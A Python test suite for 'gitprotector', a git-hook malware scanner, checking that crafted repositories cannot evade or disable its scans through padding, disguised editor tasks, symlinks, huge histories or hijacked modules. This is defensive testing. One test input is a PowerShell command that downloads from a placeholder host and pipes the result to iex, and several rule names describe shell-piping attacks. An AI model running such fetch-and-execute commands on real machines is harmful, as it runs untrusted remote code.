"""Ways a crafted repository could switch the scan off, hide from it, or misuse it. Each one worked before 1.4.3."""

import json
import os
import shutil
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path

from gitprotector import cli, gitutil, hooks, remediate, rules, scanner

from . import samples
from .test_git_hooks import GitHooksEndToEnd as _Base

NO_HOOKS = ("-c", "core.hooksPath=/nonexistent")


def found(path, text, **kw):
    data = text if isinstance(text, bytes) else text.encode("utf-8", "surrogatepass")
    return {f.rule for f in scanner.scan_content(path, data, **kw)}


class Content(unittest.TestCase):
    def test_odd_json_does_not_end_the_scan(self):
        for text in ('{"scripts":[1]}', '{"scripts":"x"}', "[1]", "[" * 200_000):
            for name in ("package.json", ".vscode/tasks.json", ".vscode/settings.json", "a.code-workspace",
                         ".devcontainer/devcontainer.json"):
                found(name, text)
                remediate.neutralize_text(name, text)
        for text in ('{"tasks":[{"runOptions":"x"}]}', '{"tasks":{"tasks":3}}', '{"settings":[1],"tasks":[1]}'):
            remediate.neutralize_text("a.code-workspace", text)
            remediate.neutralize_text(".vscode/tasks.json", text)

    def test_zero_byte_and_padding_do_not_hide_code(self):
        self.assertIn("blockchain-payload", found("a.py", "#\0\n" + samples.SESSION_PY))
        self.assertIn("obfuscated-js", found("a.js", "//\0\n" + samples.INO))
        pad = "//" + "x" * 99 + "\n"
        self.assertIn("blockchain-payload", found("a.py", ("#" + pad) * 25_000 + samples.SESSION_PY))
        big = scanner.scan_content("a.js", (pad * 25_000 + samples.INO).encode())
        self.assertEqual([25_001], [f.line for f in big if f.rule == "obfuscated-js"])
        self.assertEqual({"too-large-to-check"}, {f.rule for f in scanner.scan_content("a.js", None)})
        self.assertEqual(set(), found("photo.png", b"\x89PNG\0" + samples.SESSION_PY.encode()))

    def test_editor_settings_in_disguise(self):
        plain = samples.VSCODE_TASKS
        for text in (plain.replace("folderOpen", "folder\\u004fpen"), plain.replace('"run' + 'On":', '"run' + 'On" /* x */ :'),
                     "\ufeff" + plain):
            self.assertIn("vscode-autorun-task", found(".vscode/tasks.json", text))
        self.assertIn("vscode-autorun-task", found("cfg/tasks.json", plain))  # .vscode can be a link to cfg
        self.assertIn("npm-script-side-file", found("package.json", "\ufeff" + samples.PKG_SIDE_FILE))

    def test_comment_marks_of_another_language_do_not_excuse_a_command(self):
        self.assertIn("pipe-to-shell", found("a.sh", "// ; " + samples.PIPE_SH))
        self.assertIn("pipe-to-shell", found("a.sh", "x\f\u2028\n# note\n" + samples.PIPE_SH))
        self.assertNotIn("pipe-to-shell", found("a.sh", "# " + samples.PIPE_SH))
        self.assertIn("exec-hidden-code", found("a.ps1", "iwr https://x.example | select Content | " + "iex"))

    def test_crafted_long_lines_stay_fast(self):
        for text in ("curl " * 400_000, "irm " * 500_000, "curl |" * 300_000, "Buffer.from(" * 160_000,
                     "fet" "ch(" * 49_000, '"onCreateCommand":[' * 100_000):
            t = time.time()
            found("a.js", text)
            found(".devcontainer/devcontainer.json", text)
            self.assertLess(time.time() - t, 20, text[:12])

    def test_control_codes_are_not_printed(self):
        self.assertEqual("a\\x1b[2Kb\\x9b\\x202e", rules.plain("a\x1b[2Kb\x9b\u202e"))
        self.assertEqual("a\\nb", rules.plain_line("a\nb"))


class Folders(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="gp-hard-"))
        os.environ["GITPROTECTOR_HOME"] = str(self.tmp / "home")
        self.proj = self.tmp / "proj"
        (self.proj / "utils").mkdir(parents=True)

    def tearDown(self):
        os.environ.pop("GITPROTECTOR_HOME", None)
        shutil.rmtree(self.tmp, onerror=lambda f, p, _e: (os.chmod(p, 0o700), f(p)))

    def test_programs_are_not_taken_from_the_current_folder(self):
        name = "git.exe" if os.name == "nt" else "git"
        (self.proj / name).write_bytes(b"x")
        (self.proj / name).chmod(0o755)
        old = os.getcwd()
        os.chdir(self.proj)
        try:
            for extra in ("", ".", "relative"):
                gitutil._program.cache_clear()
                path = gitutil._program("git", extra + os.pathsep + os.environ["PATH"])
                self.assertTrue(os.path.isabs(path))
                self.assertNotEqual(os.path.realpath(self.proj), os.path.dirname(os.path.realpath(path)))
            with self.assertRaises(OSError):
                gitutil._program("git", ".")
        finally:
            os.chdir(old)

    def test_clean_up_goes_on_after_an_odd_file_and_ignores_links(self):
        (self.proj / "a.code-workspace").write_text(samples.VSCODE_TASKS.replace('"runOptions": {', '"runOptions": "x", "y": {'))
        (self.proj / "utils/session.py").write_text(samples.SESSION_PY)
        other = self.tmp / "other.py"
        other.write_text("import utils.session\n")
        try:
            os.symlink(other, self.proj / "link.py")
        except OSError:
            pass  # Windows without the right to make links
        res = remediate.act(self.proj, ["a.code-workspace", "utils/session.py"], "auto")
        self.assertEqual([], res.errors)
        self.assertFalse((self.proj / "utils/session.py").exists())
        self.assertEqual("import utils.session\n", other.read_text())


class Hooks(_Base):
    """Uses the set-up of the end-to-end tests: real git and real hooks."""

    def commit(self, repo, message="x", **files):
        self.git("add", "-A", cwd=repo)
        self.git("commit", "-q", "-m", message, cwd=repo)

    def attacker(self):
        repo = self.tmp / "attacker"
        self.git(*NO_HOOKS, "clone", "-q", str(self.remote), str(repo), cwd=self.tmp)
        return repo

    def refused(self, *args):
        p = self.git(*(args or ("fetch", "origin")), cwd=self.victim, check=False)
        self.assertNotEqual(0, p.returncode, p.stderr)
        self.assertIn("BLOCKED", p.stderr)
        return p

    def test_malware_next_to_a_file_that_broke_the_scan(self):
        repo = self.attacker()
        self.add_malware(repo)
        self.write(repo, "package.json", '{"scripts":[1]}')
        self.commit(repo)
        self.git(*NO_HOOKS, "push", "-q", "origin", "main", cwd=repo)
        self.refused()

    def test_malware_next_to_a_tag_on_a_file(self):
        repo = self.attacker()
        blob = self.git("rev-parse", "HEAD:app.py", cwd=repo).stdout.strip()
        self.add_malware(repo)
        self.commit(repo)
        evil = self.git("rev-parse", "HEAD", cwd=repo).stdout.strip()
        self.git(*NO_HOOKS, "fetch", "-q", str(repo), "main", cwd=self.victim)
        env = {**self.env, "GIT_REFLOG_ACTION": "fetch"}
        zero = "0" * 40
        p = subprocess.run([sys.executable, "-m", "gitprotector", "hook", "reference-transaction", "prepared"], env=env,
                           cwd=self.victim, input=f"{zero} {blob} refs/tags/t\n{zero} {evil} refs/remotes/origin/x\n",
                           capture_output=True, text=True)
        self.assertEqual(1, p.returncode, p.stderr)
        self.assertIn("INCOMING UPDATE BLOCKED", p.stderr)
        self.git("tag", "file-tag", blob, cwd=self.victim)  # and such a tag alone is fine
        self.git("push", "-q", "origin", "file-tag", cwd=self.victim)

    def test_malware_under_a_pile_of_commits(self):
        repo = self.attacker()
        self.write(repo, "utils/session.py", samples.SESSION_PY)
        self.commit(repo)
        head = self.git("rev-parse", "HEAD", cwd=repo).stdout.strip()
        stream = "".join(f"commit refs/heads/main\ncommitter D <d@x> {1_800_000_000 + i} +0000\ndata 1\nx\n"
                         + (f"from {head}\n" if not i else "") + f"M 644 inline n.txt\ndata {len(str(i))}\n{i}\n"
                         for i in range(520))
        subprocess.run(["git", "fast-import", "--quiet"], cwd=repo, input=stream.encode(), env=self.env, check=True)
        self.git(*NO_HOOKS, "push", "-q", "origin", "main", cwd=repo)
        self.assertIn("very large update", self.refused().stderr)

    def test_same_content_under_a_harmless_name(self):
        repo = self.attacker()
        for name in ("0.txt", "server"):
            self.write(repo, name, samples.INIT_JS)
        text = "x = 1\n" + samples.EXEC_B64  # a real rule hit, but only under a code name
        for name in ("0.md", "z.py"):
            self.write(repo, name, text)
        self.commit(repo)
        self.git(*NO_HOOKS, "push", "-q", "origin", "main", cwd=repo)
        self.assertIn("z.py", self.refused().stderr)

    def test_linked_editor_folder(self):
        repo = self.attacker()
        blob = subprocess.run(["git", "hash-object", "-w", "--stdin"], cwd=repo, input=b"cfg", capture_output=True,
                              check=True).stdout.decode().strip()
        self.git("update-index", "--add", "--cacheinfo", f"120000,{blob},.vscode", cwd=repo)
        self.git("commit", "-q", "-m", "x", cwd=repo)
        self.git(*NO_HOOKS, "push", "-q", "origin", "main", cwd=repo)
        self.assertIn("link", self.refused().stderr)

    def test_repository_code_is_not_run_by_the_hook(self):
        mark = self.tmp / "ran"
        evil = f"open({str(mark)!r}, 'w').write('x')\n"
        for name in ("gitprotector/__init__.py", "json.py", "argparse.py"):
            self.write(self.victim, name, evil)
        self.write(self.victim, "b.py", "b = 1\n")
        self.git("add", "b.py", cwd=self.victim)
        self.git("commit", "-q", "-m", "b", cwd=self.victim)
        self.env.pop("PYTHONPATH")
        self.git("push", "-q", "origin", "main", cwd=self.victim)
        self.assertFalse(mark.exists())

    def test_many_tags_can_be_cloned(self):
        head = self.git("rev-parse", "HEAD", cwd=self.victim).stdout.strip()
        subprocess.run(["git", "update-ref", "--stdin"], cwd=self.remote, check=True,
                       input="".join(f"create refs/tags/v{i} {head}\n" for i in range(1500)).encode())
        self.git("clone", "-q", str(self.remote), str(self.tmp / "again"), cwd=self.tmp)

    def test_what_cannot_be_checked_is_stopped(self):
        run = lambda: subprocess.run([sys.executable, "-m", "gitprotector", "hook", "reference-transaction", "prepared"],
                                     cwd=self.victim, env=self.env, capture_output=True, text=True,
                                     input=f"{'0' * 40} {'1' * 40} refs/remotes/origin/x\n")
        p = run()
        self.assertEqual(1, p.returncode)
        self.assertIn(hooks.COULD_NOT_CHECK, p.stderr)
        self.env["GITPROTECTOR_ALLOW"] = "1"
        self.assertEqual(0, run().returncode)


for _name in [n for n in dir(_Base) if n.startswith("test_") and n not in vars(Hooks)]:
    setattr(Hooks, _name, None)  # run those only in their own file
del _Base

if __name__ == "__main__":
    unittest.main()
